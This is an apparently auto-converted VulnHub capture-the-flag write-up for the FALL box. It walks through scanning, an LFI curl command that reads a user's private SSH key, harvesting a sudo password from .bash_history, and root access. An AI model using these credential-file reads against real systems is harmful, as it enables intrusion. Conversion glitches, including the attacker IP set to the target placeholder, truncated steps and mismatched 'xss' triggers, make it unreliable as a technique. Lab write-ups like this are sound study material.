---
id: challenge-digitalworld-local-fall-2c1a28
name: digitalworld.local: FALL
description: Welcome to my another writeup! In this VulnHub digitalworld.local: FALL box, you'll learn: Content discovery via gobuster, fuzzing GET parameter via ffuf, exploiting Local File Inclusion vulnerability, reading clear-text password in .bash_history, privilege escalation via misconfigurated Sudo permission, and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [digitalworld.local fall, xss, unknown, digitalworld.local, fall]
tools: [nmap, gobuster, ffuf, curl, file, openssl]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-b856561cbb7e
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# digitalworld.local: FALL

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-b856561cbb7e.json` (`TECH-B59831E10D3860E3`)
**Source validation:** `imported`

## When to use

- digitalworld.local: FALL
- xss
- Unknown

## Steps

### 1. Service Enumeration

Target machine IP address: {target_ip} Attacker machine IP address: {target_ip} Create 2 environment variables for future use: As usual, scan the machine for open ports via rustscan and nmap! Rustscan: nmap UDP port scan: According to rustscan and nmap result, the target machine has 7 ports are opened:

```bash
┌[siunam♥Mercury]-(~/ctf/VulnHub/digitalworld.local:FALL)-[2023.08.17|13:52:37(HKT)]
└> export RHOSTS={target_ip}
┌[siunam♥Mercury]-(~/ctf/VulnHub/digitalworld.local:FALL)-[2023.08.17|13:52:43(HKT)]
└> export LHOST=`ifconfig eth0 | grep -E 'inet [0-9]+\.[0-9]+\.[0-9]+\.[0-9]' | cut -d' ' -f10`
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/VulnHub/digitalworld.local:FALL)-[2023.08.17|13:53:09(HKT)] └> mkdir scanning; rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN scanning/rustscan.txt [...] Open {target_ip}:22 Open {target_ip}:80 Open {target_ip}:139 Open {target_ip}:443 Open {target_ip}:445 Open {target_ip}:3306 Open {target_ip}:9090 [...] PORT STATE SERVICE REASON VERSION 22/tcp open ssh syn-ack OpenSSH 7.8 (protocol 2.0) | ssh-hostkey: | 2048 c5:86:f9:64:27:a4:38:5b:8a:11:

### 2. HTTP on TCP port 80

Home page: In here, we found that the web application is using a CMS (Content Management System) called "CMS Made Simple". In the footer of the index page, we can find its version: CMS Made Simple version: 2.2.15 Let's find some public exploits for this version via searchsploit: Hmm... A few results came out. Those XSS (Cross-Site Scripting) vulnerabilities maybe useless in this case, and the RCE (Remote Code Execution) requires authentication... In the CMS, we can find some posts. "IMPORTANT!!!

**Expected:** ┌[siunam♥Mercury]-(~/ctf/VulnHub/digitalworld.local:FALL)-[2023.08.17|13:57:07(HKT)] └> searchsploit cms made simple 2.2.15 -------------------------------------------------------------------------------------------------- --------------------------------- Exploit Title | Path -------------------------------------------------------------------------------------------------- --------------------------------- CMS Made Simple 2.2.15 - 'title' Cross-Site Scripting (XSS) | php/webapps/49793.txt CMS M

### 3. Initial Foothold

After Local File Inclusion (LFI) vulnerability has been found, we can try to gain initial foothold by: 1. RCE via LFI log poisoning 2. Reading configuration files First, we can try to read CMS Made Simple configuration file: Empty? Then, I tried to read Apache access log and other logs, but no dice. After poking around, we can actually include system user qiu's private SSH key! Let's download its SSH key and SSH into the machine via that key! I'm user qiu! local.txt:

```bash
┌[siunam♥Mercury]-(~/ctf/VulnHub/digitalworld.local:FALL)-[2023.08.17|14:20:41(HKT)]
└> curl http://{target_ip}/test.php --get --data-urlencode "file=config.php"
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/VulnHub/digitalworld.local:FALL)-[2023.08.17|14:32:49(HKT)] └> curl http://{target_ip}/test.php --get --data-urlencode "file=/home/qiu/.ssh/id_rsa" -----BEGIN OPENSSH PRIVATE KEY----- b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABFwAAAAdzc2gtcn [...] ... ┌[siunam♥Mercury]-(~/ctf/VulnHub/digitalworld.local:FALL)-[2023.08.17|14:33:58(HKT)] └> curl http://{target_ip}/test.php --get --data-urlencode "file=/home/qiu/.ssh/id_rsa" > qiu_id_rsa [...] ┌[siunam♥Mercury]-

### 4. qiu to root

After gaining initial foothold on a target machine, we need to escalate our privilege. To do so, we need to enumerate the system. Bash History in qiu's home directory: Oh! The .bash_history file has no symbolic link to /dev/null! Which means we can read qiu's Bash history! In those commands history, this command stands out. This is because the clear-text password is being piped to the sudo command! Which means we found qiu's password! Now, we can view qiu's Sudo permission: Nice! User qiu can ru

**Expected:** [qiu@FALL ~]$ ls -lah [...] -rw------- 1 qiu qiu 292 Sep 5 2021 .bash_history [...] ... [qiu@FALL ~]$ cat .bash_history [...] echo "{Redacted}" | sudo -S dnf update [...] ... [qiu@FALL ~]$ sudo -l [sudo] password for qiu: Matching Defaults entries for qiu on FALL: !visiblepw, env_reset, env_keep="COLORS DISPLAY HOSTNAME HISTSIZE KDEDIR LS_COLORS", env_keep+="MAIL PS1 PS2 QTDIR USERNAME LANG LC_ADDRESS LC_CTYPE", env_keep+="LC_COLLATE LC_IDENTIFICATION LC_MEASUREMENT LC_MESSAGES", env_keep+="LC_M

### 5. Rooted

proof.txt:

**Expected:** [root@FALL ~]# cat proof.txt Congrats on a root shell! :-)

## Placeholders to review

`FALL`, `HKT`, `RHOSTS`, `LHOST`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
